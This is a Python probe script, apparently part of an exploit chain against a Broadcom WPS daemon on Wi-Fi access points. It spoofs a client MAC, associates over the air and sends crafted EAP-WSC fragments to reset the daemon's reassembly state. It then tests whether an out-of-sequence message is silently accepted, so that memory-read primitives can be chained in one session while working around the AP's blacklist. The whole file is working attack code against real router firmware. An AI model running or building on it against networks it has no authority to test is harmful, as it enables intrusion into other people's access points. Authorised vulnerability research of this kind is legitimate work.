#!/usr/bin/env python3
"""Test whether an out-of-sequence WSC Message Type is silently ignored.

Handoff §7: a read leaves a completed reassembly that wps_processMsg rejects,
so the reset after a read emits EAP-Failure and the session ends. If a
well-formed message with Version 0x10 and an out-of-sequence Message Type
returns WPS_CONT with no send, that message can be used as the read's
completion and reads can chain inside one session.

The body is:

    104A 0001 10        Version = 0x10
    1022 0001 <type>    Message Type (lands at in_data[9])
    1049 <len> <zeros>  Vendor Extension covering the rest, so the parser
                        cannot trip over the read's control words.

No overflow is sent. The probe first zeroes the daemon's global reassembly
totals with a tolerant reset: the first fragment goes out at a few candidate
ids (an MF fragment is accepted unless its id is eap_id-1), and the FACK id
resynchronises the daemon's counter. The type message then goes out in that
same clean session -- the reseed is unnecessary and the single STA slot will
not grant a second WPS start immediately. Without the clean phase a fragment
lands as a continuation of a previous read: the old header/body are reused,
in_data[9] is filler, and the daemon rejects garbage regardless of the type
sent.

Silence is the candidate; EAP-Failure, NACK, deauth or any reply is a reject.
One type per run, because every reject costs the AP's blacklist window.

usage:
  uv run python probe_wsc_type.py <bssid> --ssid <ssid> --channel 11 --type 0x0e
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import os
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from wifit3_wpsplinter import _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_ENROLLEE, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

ATTR_VERSION = 0x104A
ATTR_MSG_TYPE = 0x1022
ATTR_VENDOR_EXT = 0x1049
ATTR_UUID_E = 0x1047
ATTR_MAC_ADDR = 0x1020
ATTR_ENROLLEE_NONCE = 0x101A
ATTR_PUBLIC_KEY = 0x1032
ATTR_AUTH_TYPE_FLAGS = 0x1004
ATTR_ENCRYPT_TYPE_FLAGS = 0x1010
ATTR_CONN_TYPE_FLAGS = 0x100D
ATTR_CONFIG_METHODS = 0x1008
ATTR_RF_BANDS = 0x103C
ATTR_DEV_PASSWORD_ID = 0x1012
CLEAN_SETTLE = 0.8


def attr(attr_id: int, value: bytes) -> bytes:
    return struct.pack(">HH", attr_id, len(value)) + value


def silent_body(msg_type: int, size: int) -> bytes:
    """Version + Message Type + one Vendor Extension TLV covering the rest."""
    prefix = attr(ATTR_VERSION, b"\x10") + attr(ATTR_MSG_TYPE, bytes([msg_type & 0xFF]))
    size = max(size, len(prefix) + 4)
    return prefix + attr(ATTR_VENDOR_EXT, bytes(size - len(prefix) - 4))


def m1_body(our_mac: bytes) -> bytes:
    """A plausible M1: the positive control for the body path.

    Public key is the 192-byte big-endian value 2, a valid MODP group element
    (private exponent 1), so the registrar can compute its shared secret.
    """
    return b"".join([
        attr(ATTR_VERSION, b"\x10"),
        attr(ATTR_MSG_TYPE, b"\x04"),
        attr(ATTR_UUID_E, os.urandom(16)),
        attr(ATTR_MAC_ADDR, our_mac),
        attr(ATTR_ENROLLEE_NONCE, os.urandom(16)),
        attr(ATTR_PUBLIC_KEY, b"\x00" * 191 + b"\x02"),
        attr(ATTR_AUTH_TYPE_FLAGS, (0x0020).to_bytes(2, "big")),   # WPA2-PSK
        attr(ATTR_ENCRYPT_TYPE_FLAGS, (0x0008).to_bytes(2, "big")),  # AES
        attr(ATTR_CONN_TYPE_FLAGS, b"\x01"),                       # ESS
        attr(ATTR_CONFIG_METHODS, (0x0188).to_bytes(2, "big")),
        attr(ATTR_RF_BANDS, b"\x01"),                              # 2.4 GHz
        attr(ATTR_DEV_PASSWORD_ID, (0x0000).to_bytes(2, "big")),   # default PIN
    ])


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


def is_fack_at(ev, eap_id: int) -> bool:
    return (ev is not None and ev.eap is not None
            and ev.eap.eap_code == M.EAP_REQUEST
            and ev.eap.wsc_opcode == M.WSC_FRAG_ACK
            and not ev.eap.raw_wsc_attrs
            and ev.eap.eap_id == (eap_id & 0xFF))


async def collect(transport, seconds: float) -> list:
    events = []
    deadline = time.monotonic() + seconds
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        events.append(ev)
        print(f"[=] reply: {describe(ev)}")
    if not events:
        print("[=] reply: silence")
    return events


async def first_fragment(transport, send, body: bytes, opcode: int, base: int,
                         wait: float):
    """Send frag1 at base..base+3; returns (fack_id, event).

    Any MF fragment is accepted unless its id is eap_id-1, and the FACK is
    stamped from the daemon's own counter, so the FACK id resynchronises a
    stale session. ``event`` is set when the daemon answered with anything
    other than a FACK (Failure/NACK/reply/deauth).
    """
    for delta in range(4):
        fid = (base + delta) & 0xFF
        transport.drain()
        await send(_wsc(fid, body, opcode=opcode, declared=0xFFFF, mf=True))
        deadline = time.monotonic() + min(wait, 1.5)
        while (remaining := deadline - time.monotonic()) > 0:
            ev = await next_event(transport, min(0.5, remaining))
            if ev is None:
                continue
            if getattr(ev, "leave_frame", 0):
                return None, ev
            if ev.eap is None:
                continue
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode == M.WSC_FRAG_ACK \
                    and not ev.eap.raw_wsc_attrs:
                return ev.eap.eap_id, None
            if ev.eap.eap_code == M.EAP_REQUEST \
                    and ev.eap.wsc_opcode == M.WSC_START:
                continue    # the session's own retransmission
            return None, ev
    return None, None


async def send_final(transport, send, fack_id: int, payload: bytes,
                     opcode: int, wait: float) -> list:
    """Send the final at the FACK id; resend when the FACK is retransmitted."""
    events = []
    for _ in range(3):
        transport.drain()
        await send(_wsc(fack_id, payload, opcode=opcode, mf=False))
        events = await collect(transport, wait)
        if events and all(is_fack_at(ev, fack_id) for ev in events):
            print(f"[*] final at id {fack_id} was dropped; resending")
            continue
        return events
    return events


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 2
    iface = ifaces[0]
    if args.card:
        match = [i for i in ifaces if args.card.lower() in f"{i.name} {i.description}".lower()]
        if not match:
            print(f"[-] no card matches {args.card!r}")
            return 2
        iface = match[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 2
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 2

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 2
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_ENROLLEE, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    if args.m1:
        body = m1_body(our_mac)
        print(f"[*] M1 control, body {len(body)} bytes: {body[:16].hex()}...")
    elif args.opcode == M.WSC_MSG:
        body = silent_body(args.type, args.size)
        print(f"[*] opcode 0x04, type 0x{args.type:02x}, body {len(body)} bytes: "
              f"{body[:16].hex()}...")
    else:
        # Start/Ack have no attributes; the zero body only satisfies the
        # reassembler's length check (>= 12 bytes after the LF subtraction).
        body = bytes(args.size)
        print(f"[*] opcode 0x{args.opcode:02x}, body {len(body)} zero bytes")

    try:
        if not await assoc.associate(attempts=3):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 2
        ident, wsc, early = await enter_wps(transport, send)
        print(f"[*] wps session: identity={ident} start={wsc} early={describe(early)}")
        if early is not None or wsc is None:
            print("[-] no WPS session (wait for the STA slot)")
            return 2

        print("[*] clean phase: resetting the global reassembly")
        fid, ev = await first_fragment(transport, send, b"\x00" * 12, M.WSC_MSG, wsc, args.wait)
        if fid is None:
            print(f"[-] clean phase failed: {describe(ev) if ev else 'no FACK'}")
            return 2
        print(f"[*] reset frag1 accepted; FACK id {fid}")
        events = await send_final(transport, send, fid, b"\x00" * 12, M.WSC_MSG, CLEAN_SETTLE)
        if events and all(is_fack_at(e, fid) for e in events):
            print("[-] reset final was dropped; state not guaranteed clean")
            return 2
        if any(getattr(e, "leave_frame", 0)
               or (e.eap is not None and e.eap.eap_code == M.EAP_FAILURE)
               for e in events):
            print("[-] clean reset ended the session; wait for the STA slot")
            return 2

        print("[*] type test on the clean state")
        fid, ev = await first_fragment(transport, send, body, args.opcode, wsc, args.wait)
        if fid is None:
            print(f"[-] type frag1 not accepted: {describe(ev) if ev else 'no FACK'}")
            return 2
        events = await send_final(transport, send, fid, b"", args.opcode, args.wait)
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass

    if events and all(is_fack_at(e, fid) for e in events):
        print("[-] final was dropped on every resend; inconclusive")
        return 2

    # A reply to the completion is stamped one past the final id; ignore
    # retransmissions of the session's earlier messages.
    label = "M1" if args.m1 else f"type 0x{args.type:02x}"
    expected = (fid + 1) & 0xFF
    relevant = [e for e in events
                if getattr(e, "leave_frame", 0)
                or (e.eap is not None and e.eap.eap_id == expected)]
    if not relevant:
        print(f"[+] SILENT: {label} returned WPS_CONT with no send "
              f"-- candidate for the read completion")
        return 0
    if any(getattr(e, "leave_frame", 0) for e in relevant):
        print(f"[-] REJECTED: {label} ended the session with a deauth")
        return 1
    if any(e.eap is not None and e.eap.eap_code == M.EAP_FAILURE for e in relevant):
        print(f"[-] REJECTED: {label} returned EAP-Failure")
        return 1
    if any(e.eap is not None and e.eap.wsc_opcode == M.WSC_NACK for e in relevant):
        print(f"[-] REJECTED: {label} returned WSC_NACK")
        return 1
    print(f"[-] REPLY: {label} produced a WSC message, not silence")
    return 1


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("bssid")
    p.add_argument("--ssid", default="")
    p.add_argument("--channel", type=int, default=6)
    p.add_argument("--card", default="")
    p.add_argument("--mac", default="")
    p.add_argument("--opcode", type=lambda s: int(s, 0), default=0x04,
                   help="WPS EAP opcode: 0x01 Start, 0x02 Ack, 0x04 Msg (default)")
    p.add_argument("--type", type=lambda s: int(s, 0), default=0x0E,
                   help="WSC Message Type TLV value for opcode 0x04 (default 0x0e)")
    p.add_argument("--m1", action="store_true",
                   help="send a realistic M1 positive control (type 0x04)")
    p.add_argument("--size", type=int, default=512,
                   help="reassembled WSC body size (default 512; min 16)")
    p.add_argument("--wait", type=float, default=5.0)
    args = p.parse_args()
    if not 16 <= args.size <= 0x800:
        p.error("--size must be between 16 and 0x800")
    if args.opcode not in (0x01, 0x02, 0x03, 0x04, 0x05):
        p.error("--opcode must be one of 0x01, 0x02, 0x03, 0x04, 0x05")
    if args.m1 and args.opcode != M.WSC_MSG:
        p.error("--m1 requires --opcode 0x04")
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
